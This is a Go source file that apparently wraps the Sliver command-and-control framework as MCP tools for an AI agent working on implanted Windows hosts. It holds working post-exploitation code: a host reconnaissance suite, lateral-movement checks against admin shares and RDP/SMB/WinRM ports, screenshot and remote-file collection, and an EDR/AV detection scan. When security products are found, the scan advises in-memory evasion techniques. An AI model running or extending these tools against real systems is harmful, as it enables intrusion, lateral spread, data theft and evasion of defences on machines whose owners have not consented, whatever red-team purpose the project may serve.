package mcpserver

import (
	"context"
	"encoding/json"
	"fmt"
	"net"
	"path/filepath"
	"regexp"
	"strings"

	"github.com/Ch1ngg/sliver-mcp/internal/opsec"
	"github.com/Ch1ngg/sliver-mcp/internal/state"
	"github.com/bishopfox/sliver/protobuf/rpcpb"
	"github.com/bishopfox/sliver/protobuf/sliverpb"
	"github.com/modelcontextprotocol/go-sdk/mcp"
)

type discoveryCommand struct {
	label string
	exe   string
	args  []string
}

var discoveryCommands = []discoveryCommand{
	{label: "User Context", exe: "whoami", args: []string{"/all"}},
	{label: "Hostname", exe: "hostname", args: []string{}},
	{label: "System Info", exe: "systeminfo", args: []string{}},
	{label: "Network Config", exe: "ipconfig", args: []string{"/all"}},
	{label: "ARP Table", exe: "arp", args: []string{"-a"}},
	{label: "Active Connections", exe: "netstat", args: []string{"-ano"}},
	{label: "Local Users", exe: "net", args: []string{"user"}},
	{label: "Local Administrators", exe: "net", args: []string{"localgroup", "administrators"}},
	{label: "Shares", exe: "net", args: []string{"share"}},
	{label: "Domain Info", exe: "net", args: []string{"view", "/domain"}},
	{label: "Running Processes", exe: "tasklist", args: []string{"/v"}},
	{label: "Scheduled Tasks", exe: "schtasks", args: []string{"/query", "/fo", "LIST"}},
}

type discoveryInput struct {
	SessionID string `json:"session_id" jsonschema:"active session ID"`
}

type lateralCheckInput struct {
	SessionID string `json:"session_id" jsonschema:"source session ID"`
	TargetIP  string `json:"target_ip" jsonschema:"target IPv4 or IPv6 address"`
}

type collectEvidenceInput struct {
	SessionID       string `json:"session_id" jsonschema:"active session ID"`
	EvidenceDir     string `json:"evidence_dir,omitempty" jsonschema:"output directory under the server work directory"`
	FilesToDownload string `json:"files_to_download,omitempty" jsonschema:"comma-separated remote file paths"`
}

type discoverySummary struct {
	Hostname    string   `json:"hostname"`
	Domain      string   `json:"domain"`
	Username    string   `json:"username"`
	IsAdmin     bool     `json:"is_admin"`
	OSName      string   `json:"os_name"`
	OSVersion   string   `json:"os_version"`
	IPAddresses []string `json:"ip_addresses"`
	AccessLevel string   `json:"access_level"`
}

type evidenceFailure struct {
	Step  string `json:"step"`
	Error string `json:"error"`
}

func (s *Service) runDiscovery(ctx context.Context, sessionID string) (map[string]string, map[string]string) {
	sections := make(map[string]string, len(discoveryCommands))
	errors := make(map[string]string)
	for _, command := range discoveryCommands {
		output, err := s.executeOnSession(ctx, sessionID, command.exe, command.args)
		if err != nil {
			sections[command.label] = fmt.Sprintf("(error: %v)", err)
			errors[command.label] = err.Error()
			continue
		}
		if output == "" {
			output = "(no output)"
		}
		sections[command.label] = output
	}
	return sections, errors
}

func discoverySection(sections map[string]string, label string) string {
	output := sections[label]
	if strings.HasPrefix(output, "(error:") || output == "(no output)" {
		return ""
	}
	return output
}

func parseSystemInfo(text string) map[string]string {
	fields := make(map[string]string)
	for _, line := range strings.Split(text, "\n") {
		key, value, ok := strings.Cut(line, ":")
		if ok {
			fields[strings.TrimSpace(key)] = strings.TrimSpace(value)
		}
	}
	return fields
}

func parseWhoami(text string) (username, domain string, isAdmin bool) {
	structured := false
	userInformation := false
	userTable := false
	setUser := func(user string) {
		user = strings.TrimSpace(user)
		if strings.Contains(user, `\`) {
			domain, username, _ = strings.Cut(user, `\`)
		} else if strings.Contains(user, "@") {
			username, domain, _ = strings.Cut(user, "@")
		} else {
			username = user
		}
	}
	for _, line := range strings.Split(text, "\n") {
		stripped := strings.TrimSpace(line)
		upper := strings.ToUpper(stripped)
		switch upper {
		case "USER INFORMATION":
			structured = true
			userInformation = true
			userTable = false
			continue
		case "GROUP INFORMATION", "PRIVILEGES INFORMATION", "USER CLAIMS INFORMATION":
			userInformation = false
			userTable = false
		}
		if strings.HasPrefix(upper, "USER NAME:") {
			structured = true
			setUser(stripped[len("USER NAME:"):])
		}
		if userInformation && !userTable {
			fields := strings.Fields(stripped)
			if len(fields) == 3 && strings.EqualFold(fields[0], "user") && strings.EqualFold(fields[1], "name") && strings.EqualFold(fields[2], "sid") {
				userTable = true
				continue
			}
		}
		if userTable && username == "" {
			fields := strings.Fields(stripped)
			if len(fields) >= 2 && strings.HasPrefix(strings.ToUpper(fields[len(fields)-1]), "S-1-") {
				setUser(strings.Join(fields[:len(fields)-1], " "))
				userTable = false
				continue
			}
		}
		if strings.Contains(stripped, "S-1-5-32-544") {
			isAdmin = true
		}
		lower := strings.ToLower(stripped)
		if strings.Contains(lower, "administrator") && (strings.Contains(lower, "group") || strings.Contains(stripped, "->")) {
			isAdmin = true
		}
	}
	if username == "" && !structured {
		var lines []string
		for _, line := range strings.Split(text, "\n") {
			if line = strings.TrimSpace(line); line != "" {
				lines = append(lines, line)
			}
		}
		if len(lines) == 1 {
			setUser(lines[0])
		}
	}
	return username, domain, isAdmin
}

var ipv4AddressPattern = regexp.MustCompile(`(?i)IPv4 Address[^:]*:\s*([\d.]+)`)

func parseIPConfig(text string) []string {
	matches := ipv4AddressPattern.FindAllStringSubmatch(text, -1)
	addresses := make([]string, 0, len(matches))
	for _, match := range matches {
		if len(match) == 2 && !strings.HasPrefix(match[1], "169.254") {
			addresses = append(addresses, match[1])
		}
	}
	return addresses
}

func buildDiscoverySummary(sections map[string]string) discoverySummary {
	whoami := discoverySection(sections, "User Context")
	username, domain, isAdmin := parseWhoami(whoami)
	systemInfo := parseSystemInfo(discoverySection(sections, "System Info"))
	hostnameText := strings.TrimSpace(discoverySection(sections, "Hostname"))
	hostname := ""
	if hostnameText != "" {
		hostname = strings.TrimSpace(strings.Split(hostnameText, "\n")[0])
	}
	if hostname == "" {
		hostname = systemInfo["Host Name"]
	}
	if domain == "" {
		domain = systemInfo["Domain"]
	}
	administrators := strings.ToLower(discoverySection(sections, "Local Administrators"))
	if username != "" && strings.Contains(administrators, strings.ToLower(username)) {
		isAdmin = true
	}
	accessLevel := "user"
	if isAdmin {
		accessLevel = "admin"
	}
	return discoverySummary{
		Hostname: hostname, Domain: domain, Username: username, IsAdmin: isAdmin,
		OSName: systemInfo["OS Name"], OSVersion: systemInfo["OS Version"],
		IPAddresses: parseIPConfig(discoverySection(sections, "Network Config")), AccessLevel: accessLevel,
	}
}

func (s *Service) logDiscoveryToState(ctx context.Context, sessionID string, summary discoverySummary, source string) map[string]any {
	actions := make(map[string]any)
	if summary.Hostname == "" {
		actions["skipped"] = true
		actions["reason"] = "no hostname in summary"
		return actions
	}
	if s.state == nil {
		actions["error"] = errStateNotConfigured.Error()
		return actions
	}
	ip := ""
	if len(summary.IPAddresses) > 0 {
		ip = summary.IPAddresses[0]
	}
	update, err := s.state.UpsertTarget(ctx, state.Target{
		Hostname: summary.Hostname, IP: ip, OS: strings.TrimSpace(summary.OSName + " " + summary.OSVersion),
		Domain: summary.Domain, AccessLevel: summary.AccessLevel, Notes: "Auto-discovered via " + source,
	})
	if err != nil {
		actions["error"] = err.Error()
		return actions
	}
	actions["target"] = map[string]any{
		"action": update.Action, "target_id": update.TargetID, "hostname": update.Hostname, "reason": update.Reason,
	}
	accessLogID, err := s.state.LogAccess(ctx, sessionID, summary.Hostname, source, "active")
	if err != nil {
		actions["error"] = err.Error()
		return actions
	}
	actions["access_log_id"] = accessLogID
	description, err := json.MarshalIndent(summary, "", "  ")
	if err != nil {
		actions["error"] = err.Error()
		return actions
	}
	findingID, err := s.state.AddFinding(ctx, state.Finding{
		Title: "Discovery on " + summary.Hostname, Severity: "info", Description: string(description),
	}, summary.Hostname)
	if err != nil {
		actions["error"] = err.Error()
		return actions
	}
	actions["finding_id"] = findingID
	return actions
}

func (s *Service) discovery(ctx context.Context, _ *mcp.CallToolRequest, input discoveryInput) (*mcp.CallToolResult, any, error) {
	if err := validateRequired(input.SessionID, "session_id"); err != nil {
		return errorResult(err), nil, nil
	}
	sections, commandErrors := s.runDiscovery(ctx, input.SessionID)
	summary := buildDiscoverySummary(sections)
	var errorsValue any
	if len(commandErrors) > 0 {
		errorsValue = commandErrors
	}
	return jsonResult(map[string]any{
		"session_id": input.SessionID, "summary": summary, "sections": sections,
		"errors": errorsValue, "state_db": s.logDiscoveryToState(ctx, input.SessionID, summary, "sliver_discovery"),
	}), nil, nil
}

func pingReachable(output string) bool {
	lower := strings.ToLower(strings.TrimSpace(output))
	if strings.HasPrefix(lower, "(error:") {
		return false
	}
	for _, failure := range []string{"unreachable", "timed out", "error", "could not find host", "general failure"} {
		if strings.Contains(lower, failure) {
			return false
		}
	}
	return strings.Contains(lower, "ttl=") || strings.Contains(lower, "reply from")
}

func summarizeLateralCheck(checks map[string]string, targetIP string) map[string]any {
	ping := checks["Ping"]
	smb := checks["SMB Share Enum"]
	admin := strings.ToLower(checks["Admin Share C$"])
	adminValid := admin != "" && !strings.HasPrefix(admin, "(error:") && admin != "(no output)"
	portLabels := []string{"Port 3389 (RDP)", "Port 445 (SMB)", "Port 5985 (WinRM)"}
	openPorts := make(map[string]bool)
	for _, label := range portLabels {
		if strings.TrimSpace(strings.ToLower(checks[label])) == "true" {
			openPorts[label] = true
		}
	}
	lateralOptions := make([]string, 0, 3)
	for _, option := range []struct {
		name  string
		label string
	}{{"smb", "Port 445 (SMB)"}, {"rdp", "Port 3389 (RDP)"}, {"winrm", "Port 5985 (WinRM)"}} {
		if openPorts[option.label] {
			lateralOptions = append(lateralOptions, option.name)
		}
	}
	return map[string]any{
		"target_ip":              targetIP,
		"reachable":              pingReachable(ping),
		"smb_shares_visible":     !strings.HasPrefix(strings.ToLower(smb), "(error:") && (strings.Contains(strings.ToLower(smb), "share name") || strings.Contains(smb, `\\`)),
		"admin_share_accessible": adminValid && !strings.Contains(admin, "access is denied") && !strings.Contains(admin, "cannot find"),
		"open_ports":             openPorts, "lateral_options": lateralOptions,
	}
}

func windowsUNCHost(targetIP string) string {
	if strings.Contains(targetIP, ":") {
		return strings.ReplaceAll(targetIP, ":", "-") + ".ipv6-literal.net"
	}
	return targetIP
}

func (s *Service) lateralCheck(ctx context.Context, _ *mcp.CallToolRequest, input lateralCheckInput) (*mcp.CallToolResult, any, error) {
	if err := validateRequired(input.SessionID, "session_id"); err != nil {
		return errorResult(err), nil, nil
	}
	targetIP := strings.TrimSpace(input.TargetIP)
	if net.ParseIP(targetIP) == nil {
		return errorResult(fmt.Errorf("Invalid target IP: %q. Must be a valid IPv4/IPv6 address.", input.TargetIP)), nil, nil
	}
	uncHost := windowsUNCHost(targetIP)
	tests := []discoveryCommand{
		{label: "Ping", exe: "ping", args: []string{"-n", "2", targetIP}},
		{label: "SMB Share Enum", exe: "net", args: []string{"view", `\\` + uncHost}},
		{label: "Admin Share C$", exe: "cmd.exe", args: []string{"/c", `dir \\` + uncHost + `\C$`}},
		{label: "IPC$ Connection", exe: "net", args: []string{"use", `\\` + uncHost + `\IPC$`}},
		{label: "Port 3389 (RDP)", exe: "powershell.exe", args: []string{"-Command", "(Test-NetConnection -ComputerName " + targetIP + " -Port 3389 -WarningAction SilentlyContinue).TcpTestSucceeded"}},
		{label: "Port 445 (SMB)", exe: "powershell.exe", args: []string{"-Command", "(Test-NetConnection -ComputerName " + targetIP + " -Port 445 -WarningAction SilentlyContinue).TcpTestSucceeded"}},
		{label: "Port 5985 (WinRM)", exe: "powershell.exe", args: []string{"-Command", "(Test-NetConnection -ComputerName " + targetIP + " -Port 5985 -WarningAction SilentlyContinue).TcpTestSucceeded"}},
	}
	checks := make(map[string]string, len(tests))
	for _, test := range tests {
		output, err := s.executeOnSession(ctx, input.SessionID, test.exe, test.args)
		if err != nil {
			checks[test.label] = fmt.Sprintf("(error: %v)", err)
		} else if strings.TrimSpace(output) == "" {
			checks[test.label] = "(no output)"
		} else {
			checks[test.label] = strings.TrimSpace(output)
		}
	}
	_, cleanupErr := s.executeOnSession(ctx, input.SessionID, "net", []string{"use", `\\` + uncHost + `\IPC$`, "/delete"})
	result := map[string]any{
		"source_session": input.SessionID, "target_ip": targetIP,
		"summary": summarizeLateralCheck(checks, targetIP), "checks": checks,
	}
	if cleanupErr != nil {
		result["ipc_cleanup_error"] = cleanupErr.Error()
	}
	return jsonResult(result), nil, nil
}

func (s *Service) evidenceDirectory(requested, sessionID string) (string, error) {
	if s.workDir == "" {
		return "", fmt.Errorf("server work directory is not configured")
	}
	workDir, err := filepath.Abs(s.workDir)
	if err != nil {
		return "", fmt.Errorf("resolve work directory: %w", err)
	}
	prefix := sessionID
	if len(prefix) > 8 {
		prefix = prefix[:8]
	}
	path := requested
	if path == "" {
		path = filepath.Join("evidence", prefix)
	}
	if !filepath.IsAbs(path) {
		path = filepath.Join(workDir, path)
	}
	path, err = filepath.Abs(path)
	if err != nil {
		return "", fmt.Errorf("resolve evidence directory: %w", err)
	}
	rel, err := filepath.Rel(workDir, path)
	if err != nil || rel == ".." || strings.HasPrefix(rel, ".."+string(filepath.Separator)) || filepath.IsAbs(rel) {
		return "", fmt.Errorf("evidence_dir must be under the server work directory")
	}
	return path, nil
}

func writeEvidenceArtifact(evidenceDir, name string, data []byte, s *Service) (string, error) {
	workDir, err := filepath.Abs(s.workDir)
	if err != nil {
		return "", fmt.Errorf("resolve work directory: %w", err)
	}
	rel, err := filepath.Rel(workDir, evidenceDir)
	if err != nil {
		return "", fmt.Errorf("resolve evidence directory: %w", err)
	}
	return s.writeArtifact(filepath.Join(rel, name), name, data)
}

func evidenceDownloadName(remotePath string) string {
	name := strings.NewReplacer(`\`, "_", "/", "_").Replace(remotePath)
	return strings.ReplaceAll(name, ":", "")
}

func applyEvidenceSessionFallback(summary *discoverySummary, sessionInfo *sessionOutput) {
	if summary.Hostname != "" || sessionInfo == nil || sessionInfo.Hostname == "" {
		return
	}
	summary.Hostname = sessionInfo.Hostname
	if summary.Username == "" {
		summary.Username = sessionInfo.Username
	}
	if summary.Domain == "" {
		if domain, _, ok := strings.Cut(summary.Username, `\`); ok {
			summary.Domain = domain
		}
	}
	summary.AccessLevel = inferAccessLevel(sessionInfo.Username)
	summary.IsAdmin = summary.AccessLevel == "admin" || summary.AccessLevel == "system"
	if len(summary.IPAddresses) == 0 {
		if ip := remoteIP(sessionInfo.RemoteAddress); ip != "" {
			summary.IPAddresses = []string{ip}
		}
	}
	if summary.OSName == "" && sessionInfo.OS != "" {
		summary.OSName = sessionInfo.OS
		if sessionInfo.Arch != "" {
			summary.OSName += "/" + sessionInfo.Arch
		}
	}
}

func (s *Service) collectEvidence(ctx context.Context, _ *mcp.CallToolRequest, input collectEvidenceInput) (*mcp.CallToolResult, any, error) {
	if err := validateRequired(input.SessionID, "session_id"); err != nil {
		return errorResult(err), nil, nil
	}
	evidenceDir, err := s.evidenceDirectory(input.EvidenceDir, input.SessionID)
	if err != nil {
		return errorResult(err), nil, nil
	}
	collected := make([]string, 0, 5)
	failures := make([]evidenceFailure, 0)
	var sessionInfo *sessionOutput
	inventory, sessionErr := s.getSessions(ctx)
	switch {
	case sessionErr != nil:
		failures = append(failures, evidenceFailure{Step: "session_info", Error: sessionErr.Error()})
	case inventory == nil:
		failures = append(failures, evidenceFailure{Step: "session_info", Error: "sessions returned no response"})
	default:
		for _, session := range inventory.Sessions {
			if session != nil && session.ID == input.SessionID {
				info := sessionObject(session)
				sessionInfo = &info
				break
			}
		}
		if sessionInfo == nil {
			failures = append(failures, evidenceFailure{Step: "session_info", Error: fmt.Sprintf("Session %s not found in active sessions.", input.SessionID)})
		} else if data, marshalErr := json.MarshalIndent(sessionInfo, "", "  "); marshalErr != nil {
			failures = append(failures, evidenceFailure{Step: "session_info", Error: marshalErr.Error()})
		} else if path, writeErr := writeEvidenceArtifact(evidenceDir, "session_info.json", data, s); writeErr != nil {
			failures = append(failures, evidenceFailure{Step: "session_info", Error: writeErr.Error()})
		} else {
			collected = append(collected, path)
		}
	}

	var screenshot *sliverpb.Screenshot
	screenshotErr := s.backend.Do(ctx, func(ctx context.Context, rpc rpcpb.SliverRPCClient) error {
		var err error
		screenshot, err = rpc.Screenshot(ctx, &sliverpb.ScreenshotReq{Request: sessionRequest(input.SessionID)})
		return err
	})
	if screenshotErr == nil && screenshot == nil {
		screenshotErr = fmt.Errorf("screenshot returned no response")
	}
	if screenshotErr == nil {
		screenshotErr = embeddedResponseError(screenshot.Response, nil)
	}
	if screenshotErr == nil && len(screenshot.Data) == 0 {
		screenshotErr = fmt.Errorf("screenshot returned empty data (no active desktop?)")
	}
	if screenshotErr != nil {
		failures = append(failures, evidenceFailure{Step: "screenshot", Error: screenshotErr.Error()})
	} else if path, writeErr := writeEvidenceArtifact(evidenceDir, "screenshot.png", screenshot.Data, s); writeErr != nil {
		failures = append(failures, evidenceFailure{Step: "screenshot", Error: writeErr.Error()})
	} else {
		collected = append(collected, path)
	}

	sections, _ := s.runDiscovery(ctx, input.SessionID)
	summary := buildDiscoverySummary(sections)
	applyEvidenceSessionFallback(&summary, sessionInfo)
	discoveryData, marshalErr := json.MarshalIndent(map[string]any{"summary": summary, "sections": sections}, "", "  ")
	if marshalErr != nil {
		failures = append(failures, evidenceFailure{Step: "discovery", Error: marshalErr.Error()})
	} else if path, writeErr := writeEvidenceArtifact(evidenceDir, "discovery.json", discoveryData, s); writeErr != nil {
		failures = append(failures, evidenceFailure{Step: "discovery", Error: writeErr.Error()})
	} else {
		collected = append(collected, path)
	}

	if input.FilesToDownload != "" {
		for _, remotePath := range strings.Split(input.FilesToDownload, ",") {
			remotePath = strings.TrimSpace(remotePath)
			if remotePath == "" {
				continue
			}
			data, downloadErr := s.downloadData(ctx, input.SessionID, remotePath)
			if downloadErr != nil {
				failures = append(failures, evidenceFailure{Step: "download:" + remotePath, Error: downloadErr.Error()})
				continue
			}
			path, writeErr := writeEvidenceArtifact(evidenceDir, evidenceDownloadName(remotePath), data, s)
			if writeErr != nil {
				failures = append(failures, evidenceFailure{Step: "download:" + remotePath, Error: writeErr.Error()})
				continue
			}
			collected = append(collected, path)
		}
	}

	stateActions := make(map[string]any)
	if summary.Hostname != "" {
		stateActions = s.logDiscoveryToState(ctx, input.SessionID, summary, "sliver_collect_evidence")
		if stateActions["error"] == nil {
			findingID, findingErr := s.state.AddFinding(ctx, state.Finding{
				Title: "Evidence collected on " + summary.Hostname, Severity: "info",
				Description: fmt.Sprintf("Evidence saved to %s. Files: %d.", evidenceDir, len(collected)), EvidencePath: evidenceDir,
			}, summary.Hostname)
			if findingErr != nil {
				stateActions["error"] = findingErr.Error()
			} else {
				stateActions["evidence_finding_id"] = findingID
			}
		}
	}
	var failuresValue any
	if len(failures) > 0 {
		failuresValue = failures
	}
	status := "partial"
	if len(collected) > 0 {
		status = "collected"
	}
	return jsonResult(map[string]any{
		"status": status, "evidence_dir": evidenceDir, "session": sessionInfo, "summary": summary,
		"files": collected, "failures": failuresValue, "state_db": stateActions,
	}), nil, nil
}

func (s *Service) opsecCheck(ctx context.Context, _ *mcp.CallToolRequest, input discoveryInput) (*mcp.CallToolResult, any, error) {
	if err := validateRequired(input.SessionID, "session_id"); err != nil {
		return errorResult(err), nil, nil
	}
	var processes *sliverpb.Ps
	err := s.backend.Do(ctx, func(ctx context.Context, rpc rpcpb.SliverRPCClient) error {
		var err error
		processes, err = rpc.Ps(ctx, &sliverpb.PsReq{Request: sessionRequest(input.SessionID)})
		return err
	})
	if err != nil {
		return errorResult(fmt.Errorf("OPSEC scan error: %w", err)), nil, nil
	}
	if processes == nil {
		return errorResult(fmt.Errorf("OPSEC scan error: process scan returned no response")), nil, nil
	}
	if processes.Response != nil && processes.Response.Err != "" {
		return errorResult(fmt.Errorf("OPSEC scan error: %s", processes.Response.Err)), nil, nil
	}
	names := make([]string, 0, len(processes.Processes))
	for _, process := range processes.Processes {
		if process != nil {
			names = append(names, process.Executable)
		}
	}
	products := opsec.Detect(names)
	if len(products) == 0 {
		return jsonResult(map[string]any{
			"status": "CLEAR", "message": "No known EDR/AV products detected in process list.", "opsec_mode": opsec.Mode(),
		}), nil, nil
	}
	count := 0
	for _, signatures := range products {
		count += len(signatures)
	}
	return jsonResult(map[string]any{
		"status": "DETECTED", "message": fmt.Sprintf("Found %d EDR/AV processes across %d products.", count, len(products)),
		"products": products, "opsec_mode": opsec.Mode(),
		"recommendation": "Use with extreme caution. Consider BOF or in-memory techniques.",
	}), nil, nil
}

func (s *Service) registerDiscoveryTools() {
	mcp.AddTool(s.Server, &mcp.Tool{Name: "sliver_discovery", Description: "Run the 12-command host discovery suite and record state."}, s.discovery)
	mcp.AddTool(s.Server, &mcp.Tool{Name: "sliver_lateral_check", Description: "Check SMB, RDP, WinRM, and admin-share reachability from a session."}, s.lateralCheck)
	mcp.AddTool(s.Server, &mcp.Tool{Name: "sliver_collect_evidence", Description: "Collect session metadata, screenshot, discovery, and remote files as private evidence."}, s.collectEvidence)
	mcp.AddTool(s.Server, &mcp.Tool{Name: "sliver_opsec_check", Description: "Scan session processes against the embedded EDR and AV signatures."}, s.opsecCheck)
}
